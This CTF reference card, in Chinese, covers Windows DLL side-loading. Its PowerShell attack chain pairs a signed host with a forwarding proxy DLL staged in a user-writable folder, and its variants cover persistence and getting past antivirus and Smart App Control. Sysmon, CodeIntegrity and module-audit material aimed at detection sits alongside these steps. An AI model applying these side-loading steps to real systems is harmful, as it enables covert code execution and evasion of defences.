---
title: "CTF Misc - DLL 侧加载与签名程序配对"
categories: ["misc"]
topics:
  - "DLL 默认搜索顺序与 SafeDllSearchMode"
  - "侧加载三条件与签名宿主选择"
  - "导出表对齐与转发桩生成"
  - "catalog 签名与嵌入签名的判定差异"
  - "Sysmon 7 Signed 字段的判读陷阱"
  - "签名宿主加载非同目录模块的检测"
signals:
  - "签名程序从自身目录或用户可写目录加载同名模块"
  - "Sysmon 7 的 ImageLoaded 落在 AppData 或 Temp 下"
  - "Process Monitor 出现 NAME NOT FOUND 后紧接另一目录的 Load Image 命中"
  - "同一未签名 DLL 被多个不同厂商的签名程序加载"
  - "主程序文件哈希未变但进程行为改变"
  - "被加载模块的 Company 与宿主厂商不一致"
  - "安装目录中新出现 version.dll、winmm.dll 等常见宿主依赖"
  - "进程模块列表中出现路径不在 Windows 目录的微软签名 DLL"
load_when: "遇到签名程序行为异常但主程序未改动、或需要在可控目录准备侧加载宿主时加载，用于核对搜索顺序、导出对齐方式、catalog 签名判定与检测验证"
---

# CTF Misc - DLL 侧加载与签名程序配对

> **适用版本**：Windows 7–Windows 11 24H2；SafeDllSearchMode 默认启用；KnownDLLs 与 SetDefaultDllDirectories 的行为差异已单列
> **最后更新**：2026-12-13
> **覆盖**：DLL 搜索顺序、侧加载三条件、签名宿主与被劫 DLL 配对、导出转发与序数对齐、catalog 与嵌入签名、Sysmon 7 与内核加载回调检测
> **参考**：Microsoft DLL 搜索顺序与签名验证文档、MITRE ATT&CK T1574.001/002、Sysinternals Sysmon/sigcheck、Windows 驱动安装的 catalog 说明

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

侧加载（DLL side-loading）的现场特征很固定：**宿主程序是签名的、哈希没变、路径正常，出问题的是它顺手从身边拉起来的一个同名 DLL**。Triage 的核心不是找异常进程，而是找「模块路径与模块签名不匹配」。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| Sysmon 7 的 `ImageLoaded` 与 `Image` 在同一目录，或落在 `AppData`/`Temp`/`Users\Public` | 侧加载最典型的落点：宿主 exe 旁边放同名 DLL | 看该 DLL 的 `Signed`/`Company` 与宿主 `Company` 是否一致；路径对比 `C:\Windows\System32` 同名文件 |
| Process Monitor 里宿主先 `NAME NOT FOUND` 再在别的目录 `Load Image` 命中 | 说明系统目录缺这个 DLL（或被更高优先级路径顶掉） | 记录两次查询的完整路径，确认命中顺序符合搜索规则 |
| 主程序文件哈希与厂商发布版本一致，但进程行为改变 | 合法程序被「配对」成了 loader | `Get-FileHash` 核对宿主；重点转向 `Modules` 列表 |
| 同一未签名 DLL 在短时间内进入多个签名进程 | 一个 payload DLL 被复用到多个宿主 | Sysmon 7 按 `ImageLoaded` 聚合；看 `Hashes` 是否同一文件 |
| 模块 `Company` 字段为空或与宿主厂商不符 | 攻击者自制的代理 DLL | `Get-AuthenticodeSignature` 复核；`sigcheck -a` 看 catalog 命中 |
| 模块路径不在 `C:\Windows` 却是微软签名 | 从 System32 拷出来的系统 DLL（代理/转发用） | 这是「合法签名 + 非法位置」，必须靠路径定罪 |
| 宿主命令行与父进程完全正常，但网络/文件行为异常 | 执行流在 DLL 的 `DllMain` 或导出函数里 | 对宿主进程做 `pe-sieve`/`hollows_hunter` 内存扫描 |
| 安装目录出现 `version.dll`、`winmm.dll`、`dbghelp.dll` 等新增文件 | 已知高价值宿主依赖被投放 | 对比安装包清单；看文件创建时间与用户 |
| 进程加载的模块版本号低于系统同名 DLL | 代理 DLL fake 了版本资源骗过版本查询 | 对比 `FileVersionInfo` 与 `C:\Windows\System32` 同名文件 |

一句判别：**签名只管「文件是谁签的」，不管「它该在哪」。** 侧加载全部攻击性都来自这个错位——所以判读顺序永远是「路径 → 厂商 → 签名状态」，而不是先看签名。

## 核心知识点

### 侧加载的三条件

能被稳定复现的侧加载，必须同时满足三条，缺一不可：

1. **签名宿主**：宿主 exe 有有效签名（最好是微软、Adobe、Oracle、VMware 这类被系统信任的厂商），这样 UAC、SmartScreen、AppLocker 的默认策略都不会拦它。没有签名的宿主只是「自己写个 loader」，隐蔽性差一个量级。
2. **可控的搜索路径**：宿主加载 DLL 时走默认搜索顺序，且某个优先级高于系统目录的位置对攻击者可写。生产环境常见可写位置：安装目录（若权限配置松）、`C:\Users\Public\`、`%TEMP%`、用户 profile 下的应用数据目录；配合 `..\` 相对路径还能把「宿主所在目录」替换成「宿主上一级目录」。
3. **缺失或可替换的 DLL**：要么系统里根本没这个 DLL（宿主按需加载，如 `xinput1_3.dll`、`d3dx9_43.dll` 在未装运行库的机器上缺失），要么能用更高优先级路径下的同名文件顶掉系统版本。

反向排除同样重要：`KnownDLLs` 里登记的模块（`kernel32`、`user32`、`gdi32`、`advapi32`、`ole32`、`shell32`、`comdlg32`、`comctl32`、`rpcrt4`、`oleaut32`、`ws2_32`、`msvcrt` 等）强制从 `%SystemRoot%\System32` 加载，侧加载无效；宿主若调用了 `SetDefaultDllDirectories(LOAD_LIBRARY_SEARCH_SYSTEM32)` 或清单里写了私有程序集重定向，默认顺序也被关掉。

版本窗口：默认搜索顺序从 Windows XP SP2 起因 SafeDllSearchMode 生效，Windows 7–11 行为一致；`SetDefaultDllDirectories` 需要 Windows 8 / Server 2012 起。当前状态：**条件可用**——现代 Windows 11 上 Smart App Control 会拦未签名 DLL 的加载，需借签名宿主 + 已签名代理 DLL 绕过。

### DLL 默认搜索顺序与三个开关

SafeDllSearchMode 开启（默认）时，`LoadLibrary("foo.dll")` 的查找顺序是：

1. 应用程序所在目录（exe 的目录，不是 DLL 的目录）
2. 系统目录 `C:\Windows\System32`
3. 16 位系统目录 `C:\Windows\System`
4. Windows 目录 `C:\Windows`
5. 当前工作目录（CWD）
6. `PATH` 环境变量中的目录

SafeDllSearchMode 关闭时，第 5 步 CWD 前移到第 2 位——这就是「在 CWD 放 DLL」老手法成立的原因。注册表位置：

```text
HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\SafeDllSearchMode
```

三个能改写这个顺序的开关（侧加载工程的成败常取决于宿主用了哪个）：

| 开关 | 效果 | 对侧加载的影响 |
| --- | --- | --- |
| `LoadLibraryEx(..., LOAD_WITH_ALTERED_SEARCH_PATH = 0x8)` | 把「应用程序目录」替换成 `lpFileName` 所在目录 | 宿主用绝对路径加载自己的 DLL 时，会从**该 DLL 所在目录**解析依赖 → 依赖项侧加载窗口打开 |
| `SetDefaultDllDirectories(LOAD_LIBRARY_SEARCH_SYSTEM32 = 0x800)` | 只从 System32 加载，默认顺序废弃 | 侧加载完全失败 |
| `AddDllDirectory(dir)` + `LOAD_LIBRARY_SEARCH_USER_DIRS = 0x400` | 显式白名单目录 | 只有命中白名单时有效，攻击者需能写入该目录 |

补充一个 CTF 中高频的细节：`..\` 相对路径侧加载不是「路径穿越」，而是**把宿主复制到 `C:\Users\Public\x\` 用完即删**，让 exe 目录变成用户可写目录；宿主自带的相对路径依赖（如 `..\lib\foo.dll`）就会从 `C:\Users\Public\lib\` 解析。这条在只读安装目录的场景下几乎是唯一解。

### 导出表对齐：转发桩 vs 真实实现

DLL 被加载后，宿主会 `GetProcAddress` 一批函数。代理 DLL 必须让这些查找都成功，否则轻则宿主功能缺失，重则 `0xC0000139`（`STATUS_ENTRYPOINT_NOT_FOUND`）直接崩。

三种对齐方式：

- **全量转发**：用一个 `.def` 把原 DLL 的每个导出都转发给改名后的真实 DLL。链接器语法是 `导出名=真实DLL.导出名`，编译产物里该导出的 RVA 落在导出目录内、指向 `"真实DLL.函数名"` 字符串。转发目标**只能写 DLL 名，不能写路径**，因此真实 DLL 必须放在同一搜索路径里（通常就是旁边改个名的系统 DLL）。
- **偷梁换柱**：复刻原 DLL 的导出表（用 `dumpbin /exports` 或 `pefile` 取出名称与序号），但只有需要劫持的那几个函数指向自己的实现，其余转发给真身。这样宿主功能完整，payload 只在特定调用点触发。
- **序数导出**：宿主用 `GetProcAddress(h, MAKEINTRESOURCE(n))` 时，代理 DLL 必须提供相同序号。`dumpbin /exports` 输出的序号列直接照抄到 `.def` 的 `@n` 后面。

一条容易踩的硬限制：**转发导出不能指向自己**（同名会递归解析回代理 DLL，加载直接失败）。所以标准做法是把系统 DLL 复制到旁边改名（`version.dll` → `real_version.dll`），再让代理 DLL 转发到 `real_version.*`。

### catalog 签名与嵌入签名：两种完全不同的机制

Windows 的 PE 签名有两条独立路径：

- **嵌入签名**：证书直接放在 PE 的 `IMAGE_DIRECTORY_ENTRY_SECURITY`（数据目录第 5 项）指向的 Attribute Certificate Table 里。自签名/商用签名都是这种，`signtool sign` 写的就是它。用 `dumpbin /headers` 能直接看到 `Certificate Table` 的大小。
- **catalog 签名**：签的不是文件，而是一个 `.cat` 文件，里面记录一批文件的哈希。系统 DLL 绝大多数走这条——catalog 存在 `C:\Windows\System32\CatRoot\{F750E6C3-38EE-11D1-85E5-00C04FC295EE}\` 下，由 `WinVerifyTrust` 按哈希反查。

这带来两个方向相反的判读陷阱：

- `sigcheck -a`、`Get-AuthenticodeSignature` 默认**会查 catalog**，所以从 System32 拷出来的 `version.dll` 依然显示 `Valid` + `Microsoft Windows`。**签名有效完全不能证明位置合法**。
- 而 Sysmon 7 的 `Signed` 字段只反映**嵌入签名**，对 catalog 签名的系统 DLL 可能显示 `false`（依赖版本与配置）。所以**`Signed: false` 不能单独定罪**，必须结合路径与 `sigcheck -a` 复核。

检测侧的正确姿势是三元组：`ImageLoaded` 路径是否在系统目录 → `Company`/`OriginalFileName` 是否与路径自洽 → catalog 中是否存在该路径+哈希的记录。任何一项对不上，才是结论。

### 常见宿主与被劫 DLL 的配对

宿主选择决定成功率，下面是长期有效的高价值配对（触发点均为「宿主启动早期按名加载，且该名不在 KnownDLLs」）：

| 被劫 DLL | 典型宿主类型 | 宿主加载时机 | 备注 |
| --- | --- | --- | --- |
| `version.dll` | 任意用 `GetFileVersionInfo*` 的程序 | 启动早期 | 最通用；代理后仍需转发全部 version 导出 |
| `winmm.dll` | 多媒体/播放器/部分安装器 | 启动中期 | 转发 `PlaySound`、`timeGetTime` 等 |
| `dbghelp.dll` | 带崩溃上报的程序、部分游戏 | 崩溃或首次调用栈回溯 | 系统目录版本常被优先加载，需要确认时序 |
| `cryptbase.dll` | 用 `CryptAcquireContext` 的程序 | 首次加密调用 | 很多进程已提前加载，窗口较窄 |
| `xinput1_3.dll` / `d3dx9_43.dll` | 游戏、DirectX 程序 | 初始化 DirectX | 机器未装运行库时天然「缺失」，不需要删文件 |
| `msimg32.dll` / `msvfw32.dll` | 图形/视频处理程序 | 首次绘图或解码 | 触发面窄，适合定向 |
| `dxgi.dll` / `d3d11.dll` | 游戏、渲染程序 | 创建交换链前 | 需宿主从 exe 目录加载，实测常见 |
| `TextShaping.dll` | Office 类、浏览器类程序 | 文本渲染初始化 | 现代 Windows 上解析路径复杂，需 Procmon 确认 |

通用规律：**宿主启动越早期按名加载、且系统目录里没有同名文件（或优先查 exe 目录）的 DLL，成功率越高。** 所有配对都必须用 Process Monitor 实测「第一次 `Load Image` 的完整路径来自哪里」，不要照抄清单。

### 检测侧：从模块加载到内核回调

用户态与内核态各有抓手：

- **Sysmon 7（Image loaded）**：字段 `Image`、`ImageLoaded`、`Signed`、`Signature`、`SignatureStatus`、`Company`、`Description`、`Product`、`OriginalFileName`、`Hashes`。最高价值规则不是「Signed=false」，而是**`ImageLoaded` 不在 `C:\Windows\` 下但 `Image` 是签名程序**，以及 `Company` 与 `Image` 厂商不一致。
- **Sysmon 1 + 7 关联**：`Image` 相同、时间相近的 7 号事件构成该进程的模块加载序列；侧加载 DLL 通常出现在序列的第 1–3 个。
- **Sysmon 11（FileCreate）**：安装目录/用户可写目录里出现 `version.dll`、`winmm.dll` 等文件，且时间早于宿主启动，是前置信号。
- **内核回调**：`PsSetLoadImageNotifyRoutine` 是所有模块加载的必经点（驱动侧），能拿到 `FullImageName`、`ProcessId`、`ImageInfo`，是实现「路径 + 签名 + 白名单」判定的最底层手段；`PsSetCreateProcessNotifyRoutineEx` 用来把宿主进程与后续加载关联。
- **CodeIntegrity 日志**：WDAC/Smart App Control 拦截时 `Microsoft-Windows-CodeIntegrity/Operational` 出 3033（阻止）/3077（审计），字段里有被拦文件的路径与签名者——这是「未签名 DLL 被签名的宿主拉起」最直接的证据。
- **ETW-TI**：不直接覆盖模块加载，但 `KERNEL_THREATINT_TASK_...` 系列可佐证同进程的内存写入/映射行为，与 7 号事件时间对齐后能还原「哪个 DLL 先被写入再被加载」。

一句话：**用户态看路径错位，内核态看加载回调，策略层看 CodeIntegrity。**

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/算法层是 SafeDllSearchMode 决定的搜索顺序与签名信任链（嵌入签名与 catalog 签名两套独立机制）；L2 实现/库层是侧加载三条件、导出表对齐（全量转发、偷梁换柱、序数导出）与代理 DLL 的 DllMain 约束；L3 工具/环境层是 Sysmon 7、CodeIntegrity 3033/3077、PsSetLoadImageNotifyRoutine 与 pe-sieve；L4 题型/出题层是「路径 → 厂商 → 签名状态」的判读顺序。签名只回答文件是谁签的，不回答它该在哪。
- **L1｜SafeDllSearchMode 的搜索顺序仍是侧加载的地基**：仍然成立。Win7 到 Win11 24H2（2024 年）行为一致，exe 目录优先于 System32 是所有 exe 目录侧加载的前提；能改写它的三个开关（LOAD_WITH_ALTERED_SEARCH_PATH、LOAD_LIBRARY_SEARCH_SYSTEM32、AddDllDirectory 白名单）决定单个工程成败，宿主动了哪个必须实测而不是猜。
- **L1｜catalog 签名与嵌入签名是两条不同的路径**：仍然成立。系统 DLL 绝大多数靠 CatRoot 下的 .cat 按哈希反查，嵌入签名才写在 PE 的安全目录里；两者的后果是「签名有效」与「位置合法」完全解耦——从 System32 拷出来的 version.dll 复制到用户目录后仍可能通过签名检查，定罪只能靠路径与同名文件哈希对比。
- **L2｜侧加载三条件缺一不可**：条件可用。签名宿主、可控搜索路径、缺失或可替换的 DLL 三条同时成立才能稳定复现；KnownDLLs 里的模块（kernel32、user32、ole32 与 ws2_32 等）强制从 System32 加载，宿主调过 SetDefaultDllDirectories 或清单里写了私有程序集重定向时默认顺序也被关掉，先在 dumpbin /imports 上排掉这两类。
- **L2｜转发目标不能写路径，也不能指向自己**：仍然成立。链接器只接受「导出名=模块名.导出名」，真实 DLL 必须复制到同一搜索路径并改名，否则会递归解析回代理导致加载失败；序数导出要逐个抄进 .def，漏一个就是 GetProcAddress 返回 NULL 或 0xC0000139（STATUS_ENTRYPOINT_NOT_FOUND）。
- **L2｜catalog 与嵌入签名的判读不能靠单一工具下结论**：条件可用。不同版本的工具是否查询 catalog 并不一致，同一文件在 Get-AuthenticodeSignature 与 sigcheck 下可能给出不同答案；可靠做法是把签名结论固定为三元组——路径是否在系统目录、Company 与 OriginalFileName 是否与路径自洽、catalog 里是否存在该路径加哈希的记录，三者都对上才认。
- **L3｜Smart App Control 与 WDAC 会先于侧加载生效**：窗口收窄。SAC 只在全新安装且未关闭的机器上启用，并且只在部分地区放开、一旦关闭无法在该系统上重新打开，所以「这台机器有没有 SAC」本身就是变量；被拦时证据在 Microsoft-Windows-CodeIntegrity/Operational 的 3033（阻止）与 3077（审计），先查策略再改技术路线。
- **L3｜内核加载回调是唯一绕不过的观测点**：仍然成立。PsSetLoadImageNotifyRoutine 在模块映射完成、初始化未完成时触发，能拿到 FullImageName 与 ProcessId，用户态怎么改搜索顺序都改不掉这条记录；这也是「回调看到的信息」与「最终生效模块」可能不一致的根源，评估检测面时必须按有回调的假设算。
- **L4｜题型判据：主程序哈希没变但行为变了**：仍然成立。签名宿主被「配对」成 loader 时，宿主文件哈希与厂商发布版本一致、命令行与父进程也正常，异常只在 Modules 列表里；因此判读顺序固定为路径 → 厂商 → 签名状态，先看签名会同时放过「合法签名非法位置」并误杀「catalog 签名显示 false」两类。
- **验证**：用 `(Get-Process App).Modules | Where-Object { $_.FileName -notlike 'C:\Windows\*' } | Select-Object ModuleName,FileName,@{n='Company';e={$_.FileVersionInfo.CompanyName}}` 列出所有错位模块，再对可疑项跑 `dumpbin /headers` 看 machine 是否与宿主一致、用 signtool 的完整校验复核签名来源；结论必须写成「路径 + 厂商 + 签名」三元组，只写其中一项等于没验证。

## 攻击链与解题流程

### Step 1 找一个「按名加载且会失败」的宿主

**目的**：确认宿主确实在启动早期按默认顺序找某个 DLL，且该查找会落到可控目录或落空。

**命令**：

```powershell
# 快照差集法：抓宿主启动过程中加载的非 Windows 目录模块（替代 Procmon 手工过滤）
$exe = 'C:\Program Files\Vendor\App\App.exe'
$p = Start-Process $exe -PassThru
$seen = @{}
for ($i = 0; $i -lt 300; $i++) {
    try { $p.Refresh(); foreach ($m in $p.Modules) { $seen[$m.FileName] = $m.ModuleName } } catch {}
    Start-Sleep -Milliseconds 20
}
$seen.GetEnumerator() | Where-Object { $_.Key -notlike 'C:\Windows\*' } |
    Sort-Object Key | Format-Table ModuleName, Key -AutoSize
```

**失败分支**：`Start-Process` 抛 `The specified executable is not a valid application` 说明是 32 位宿主且当前是 64 位 PowerShell 的路径问题，换用完整路径；`$seen` 里全是 `C:\Windows\*` 说明该宿主用 `SetDefaultDllDirectories` 或清单固定了搜索路径，换宿主；`Modules` 抛 `Access is denied` 说明进程有保护，用管理员或换 `Get-Process -Id` 加 `-IncludeUserName`。

### Step 2 确认搜索顺序与可控路径

**目的**：确认目标 DLL 不在 KnownDLLs、宿主的 SafeDllSearchMode 状态、以及哪个目录能抢先命中。

**命令**：

```powershell
# 1) 是否在 KnownDLLs（在里面就别试了）
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs" |
    Select-String -Pattern 'version|winmm|dbghelp|cryptbase'
# 2) SafeDllSearchMode（1=启用，CWD 靠后；0=CWD 优先）
Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager' -Name SafeDllSearchMode |
    Select-Object SafeDllSearchMode
# 3) 宿主 exe 的清单/依赖，判断有没有私有程序集重定向
$exe = 'C:\Program Files\Vendor\App\App.exe'
[System.Diagnostics.FileVersionInfo]::GetVersionInfo($exe) | Format-List *
dumpbin /dependents $exe
# 4) 目标 DLL 系统版本是否存在（缺失=天然缺口）
Test-Path 'C:\Windows\System32\version.dll'
```

**失败分支**：`reg query` 返回 `ERROR: The system was unable to find the specified registry key` 说明该键被策略裁剪，按默认值（启用）处理；`dumpbin` 不在 PATH 里则用 VS 开发者命令提示符，或改用 `Get-Command dumpbin`；若第 4 步显示系统 DLL 存在且宿主目录无写权限，转向 `..\` 复制宿主到 `C:\Users\Public\` 的方案。

### Step 3 对齐导出表并生成代理 DLL

**目的**：让代理 DLL 提供宿主需要的全部导出，功能不崩、payload 能触发。

**命令**：

```powershell
# 取原 DLL 的导出名与序号（照抄进 .def）
dumpbin /exports C:\Windows\System32\version.dll | Select-String -Pattern '^\s+\d+'
# 生成转发 .def：把真实 DLL 改名放旁边，导出全部转发
# 文件 real_version.dll = 从 System32 复制并改名
@'
LIBRARY version
EXPORTS
    GetFileVersionInfoSizeW=real_version.GetFileVersionInfoSizeW
    GetFileVersionInfoSizeA=real_version.GetFileVersionInfoSizeA
    GetFileVersionInfoW=real_version.GetFileVersionInfoW
    GetFileVersionInfoA=real_version.GetFileVersionInfoA
    VerQueryValueW=real_version.VerQueryValueW
    VerQueryValueA=real_version.VerQueryValueA
    GetFileVersionInfoSizeExW=real_version.GetFileVersionInfoSizeExW @7
    GetFileVersionInfoExW=real_version.GetFileVersionInfoExW @8
'@ | Set-Content -Encoding ASCII version.def
# 编译（VS 开发者命令提示符）
# cl /LD /EHsc version.def proxy.cpp /link /DEF:version.def
dumpbin /exports .\version.dll | Select-String -Pattern 'forwarder|real_version'
```

**失败分支**：`dumpbin /exports` 输出为空说明目标 DLL 用序数导出或没有导出表，改从 `pefile` 的 `DIRECTORY_ENTRY_EXPORT` 取；链接报 `LNK2001: unresolved external symbol` 说明 `.def` 里写了转发却同时存在同名实现，删掉重复声明；加载后宿主报 `0xC0000139`（`STATUS_ENTRYPOINT_NOT_FOUND`）说明漏了某个导出，用 `dumpbin /imports 宿主.exe` 反查缺哪个。

### Step 4 组装目录并触发

**目的**：把签名宿主、代理 DLL、真实 DLL 摆到同一可控目录，让搜索顺序命中代理。

**命令**：

```powershell
$dst = 'C:\Users\Public\ldr'
New-Item -ItemType Directory -Force -Path $dst | Out-Null
Copy-Item 'C:\Program Files\Vendor\App\App.exe' $dst -Force
Copy-Item .\version.dll        $dst -Force      # 代理（未签名或签名者不符）
Copy-Item C:\Windows\System32\version.dll "$dst\real_version.dll" -Force  # 真身，仍带微软签名
# 触发：从该目录启动宿主，exe 目录即第 1 搜索位
$p = Start-Process "$dst\App.exe" -WorkingDirectory $dst -PassThru
Start-Sleep -Seconds 2
$p.Modules | Where-Object { $_.FileName -like "$dst\*" } |
    Select-Object ModuleName, FileName
```

**失败分支**：代理模块没出现在 `Modules` 里说明搜索顺序没命中——检查宿主是否用绝对路径 `LoadLibrary` 或开了 `LOAD_LIBRARY_SEARCH_SYSTEM32`；宿主启动即退出且事件日志有 `0xC0000139`/`0xC0000142`，说明导出缺失或 `DllMain` 崩溃，先用只做 `return TRUE` 的空 `DllMain` 验证；若被杀软删除，说明代理 DLL 未签名且被静态特征命中，换签名宿主 + 已签名代理（或改走「合法 DLL 劫持」路线）。

### Step 5 验证加载归属与检测面

**目的**：确认 DLL 真被宿主加载、执行流在预期位置，并核对留下了哪些遥测。

**命令**：

```powershell
# 1) 模块是否在，路径对不对
$p = Get-Process -Name App -ErrorAction SilentlyContinue | Select-Object -First 1
$p.Modules | Where-Object { $_.FileName -notlike 'C:\Windows\*' } |
    Select-Object ModuleName, FileName, @{n='Company';e={$_.FileVersionInfo.CompanyName}}
# 2) 签名状态：注意 catalog 签名的系统 DLL 拷贝仍显示 Valid
Get-AuthenticodeSignature 'C:\Users\Public\ldr\version.dll' |
    Select-Object Status, StatusMessage,
        @{n='Signer';e={$_.SignerCertificate.Subject}}
sigcheck -a -h -q "C:\Users\Public\ldr\version.dll"
# 3) 遥测：Sysmon 7 中该宿主的加载序列
Get-WinEvent -FilterHashtable @{
    LogName='Microsoft-Windows-Sysmon/Operational'; Id=7
} -MaxEvents 200 | Where-Object { $_.Message -match 'ldr\\App.exe' } |
    ForEach-Object { ($_.Message -split "`n" | Select-String 'ImageLoaded|Signed|Company|Hashes') -join '; ' }
# 4) 内存侧复核
& "$env:TOOLS\pe-sieve64.exe" /pid $p.Id /dmode 3 /shellc 0
```

**失败分支**：`Get-AuthenticodeSignature` 对 `real_version.dll` 返回 `HashMismatch` 说明复制过程损坏了文件，重新 `Copy-Item`；Sysmon 7 查不到记录说明未安装 Sysmon 或 `ImageLoad` 事件被配置过滤，改用 `Get-WinEvent` 查 11 号文件创建事件；`pe-sieve` 报 `failed to open process` 说明权限不足，用 `SeDebugPrivilege` 提升或换 `hollows_hunter` 全机扫。

## 常见变体与绕过

1. **经典侧加载（exe 目录）** → 条件：宿主安装目录可写，或把宿主复制到用户目录 → 差异：最标准形态，代理 DLL 与宿主同目录，Sysmon 7 直接暴露。
2. **`..\` 相对路径侧加载** → 条件：只读安装目录 + 宿主自带 `..\lib\x.dll` 依赖 → 差异：不复制宿主，只在上一级目录建 `lib\` 放代理 DLL，路径更「像正常结构」。
3. **CWD 侧加载** → 条件：`SafeDllSearchMode=0` 或宿主用 `LoadLibrary` 相对名且不开 `LOAD_LIBRARY_SEARCH_SYSTEM32` → 差异：DLL 可放任意 CWD，包括临时目录；Win10 之后默认关不掉，需先改注册表。
4. **缺 DLL 补位** → 条件：机器未装 VC++/DirectX 运行库（`msvcp140.dll`、`xinput1_3.dll` 缺失） → 差异：不需要碰任何系统文件，缺口天然存在，检测方难以用「文件被替换」发现。
5. **代理 + 转发全量导出** → 条件：宿主对功能完整性要求高 → 差异：代理 DLL 只做转发的壳，payload 在 `DllMain` 或某个热点导出里执行；需要真实 DLL 改名同存。
6. **只劫持一个导出** → 条件：宿主只调少数函数 → 差异：其余导出全转发，payload 只挂在 `VerQueryValueW` 这类必调入口，行为最隐蔽。
7. **系统 DLL 改名代理** → 条件：需要代理 DLL 本身带微软签名 → 差异：直接复制 System32 的 DLL 改名真身，代理部分自己签或干脆转发壳；「签名有效」让自动判定失效，只能靠路径。
8. **manifest 私有程序集重定向** → 条件：宿主支持 `.local` 或 SxS 清单 → 差异：把 DLL 与环境清单放一起即可改变解析结果，路径不在 exe 目录也可能被选中。
9. **COM 进程内组件劫持** → 条件：宿主注册了 `InprocServer32` 且指向可写路径 → 差异：不依赖文件名搜索，走 CLSID 解析，Sysmon 7 里表现为「宿主加载了非预期路径的 DLL」。
10. **签名宿主 + 无文件落地（内存裁剪）** → 条件：能先在宿主里拿到一次执行 → 差异：DLL 写出即删、只在内存里保留映射，靠 Sysmon 11 抓不到，需要内存扫描。
11. **计划任务/服务触发** → 条件：需要持久化而非一次性执行 → 差异：把宿主路径指向用户目录，触发方变成 `schtasks.exe`/`services.exe`，父进程链路不同。

## 工具与脚本模板

| 工具 | 用途 | 关键参数/版本 |
| --- | --- | --- |
| Process Monitor | 抓 `CreateFile`/`Load Image` 的完整路径与 `NAME NOT FOUND` | 过滤器 `Operation is Load Image`、`Result is NAME NOT FOUND` |
| sigcheck | 查嵌入签名与 catalog 签名、算哈希 | `-a`（全部信息）、`-h`（哈希）、`-q`（安静） |
| dumpbin | 读导出表/依赖表 | `/exports`、`/dependents`、`/headers`（看 Certificate Table） |
| CFF Explorer / PE-bear | 手工看导出目录与转发字符串 | 导出表里 RVA 指向 `DllName.Func` 即转发 |
| Sysmon | 事件 7 模块加载、11 文件创建 | 7 号看 `ImageLoaded`/`Signed`/`Company`/`Hashes` |
| System Informer | 看进程模块与厂商列 | 进程属性 → `Modules`，显示 Path/Company/Version |
| pe-sieve | dump 非系统模块与内存异常 | `/pid <pid> /dmode 3` |
| hollows_hunter | 全机扫可疑模块加载 | `-r -n 4 -s` |
| api-monitor | 观察 `LoadLibrary`/`GetProcAddress` 调用序列 | 挂 `kernel32.dll` 的加载类 API |
| Dependency Walker / lucasg/Dependencies | 静态看缺失依赖 | 打开宿主看标红模块 |
| Autoruns | 查 COM/服务/计划任务里的宿主路径 | 过滤 `InprocServer32`、非微软签名项 |
| YARA | 静态匹配代理 DLL 的转发特征 | 规则匹配导出表转发 + `DllMain` 里 `VirtualAlloc` |

可复制的「签名模块自查」脚本（输入进程名，输出每个模块的路径/签名/厂商并标注错位）：

```powershell
# modules-audit.ps1 —— 找出「签名宿主加载了错位模块」的进程
# 输入：-ProcessName 进程名（不带 .exe）；输出：模块表，重点看 InWindows=False 的行
param([Parameter(Mandatory)][string]$ProcessName)
$p = Get-Process -Name $ProcessName -ErrorAction Stop
$p.Modules | ForEach-Object {
    $sig = $null
    try { $sig = Get-AuthenticodeSignature -FilePath $_.FileName -ErrorAction Stop } catch {}
    $vi = $_.FileVersionInfo
    [pscustomobject]@{
        Process   = $ProcessName
        Module    = $_.ModuleName
        Path      = $_.FileName
        InWindows = ($_.FileName -like 'C:\Windows\*')
        Status    = if ($sig) { $sig.Status } else { 'ERR' }
        Signer    = if ($sig -and $sig.SignerCertificate) {
                        ($sig.SignerCertificate.Subject -split ',')[0]
                    } else { '' }
        Company   = $vi.CompanyName
        Version   = $vi.FileVersion
    }
} | Sort-Object InWindows, Status | Format-Table -AutoSize
# 判读：
#   InWindows=False + Status=Valid + Signer='CN=Microsoft Windows' => 系统 DLL 被拷到非系统目录（转发真身/代理壳）
#   InWindows=False + Status=NotSigned + 宿主有厂商签名          => 典型侧加载 payload
#   InWindows=False + Company 与宿主厂商不一致                   => 第三方组件或伪装，需人工确认
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 把 `Signed: false` 直接当恶意 | catalog 签名的系统 DLL 在 Sysmon 7 上也可能是 false，误判一片 | 用 `sigcheck -a -h <file>` 复核 catalog；看 `Get-AuthenticodeSignature` 的 `Status` |
| 把签名 `Valid` 当合法 | 从 System32 拷出的 DLL 仍带微软签名，通过所有签名检查 | 只信路径：`$_.FileName -like 'C:\Windows\*'`；对比同名文件哈希 |
| 宿主调了 `SetDefaultDllDirectories` 还去侧加载 | 代理 DLL 不加载，宿主一切正常 | `dumpbin /imports 宿主.exe | Select-String SetDefaultDllDirectories`；`api-monitor` 看调用 |
| 劫持的 DLL 在 KnownDLLs 里 | 无论放哪都从 System32 加载 | `reg query "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs"` 匹配模块名 |
| 转发目标写绝对路径 | 链接或加载失败（forwarder 只接受 DLL 名） | 看导出目录里的转发字符串是否含 `\`；改为同目录改名 DLL |
| 序数导出未对齐 | `GetProcAddress` 返回 NULL，宿主静默失效或崩 | `dumpbin /exports 原DLL` 对比序号列；`GetProcAddress` 后用 `GetLastError` 检查 |
| 只复制 exe 不带依赖 | 启动即 `0xC000007B`/`0xC0000135` | `dumpbin /dependents` 逐个补齐；或从原目录整目录复制 |
| 32/64 位混用 | `0xC000007B`（`STATUS_INVALID_IMAGE_FORMAT`） | `dumpbin /headers` 看 `machine (x64)`/`(x86)`；代理 DLL 与宿主位数一致 |
| 往 System32 放 DLL 要求管理员 | 复制被拒或 UAC 弹窗，落地痕迹明显 | 改用 exe 目录/`..\`/CWD 方案；`icacls` 先确认可写 |

## 进阶方向

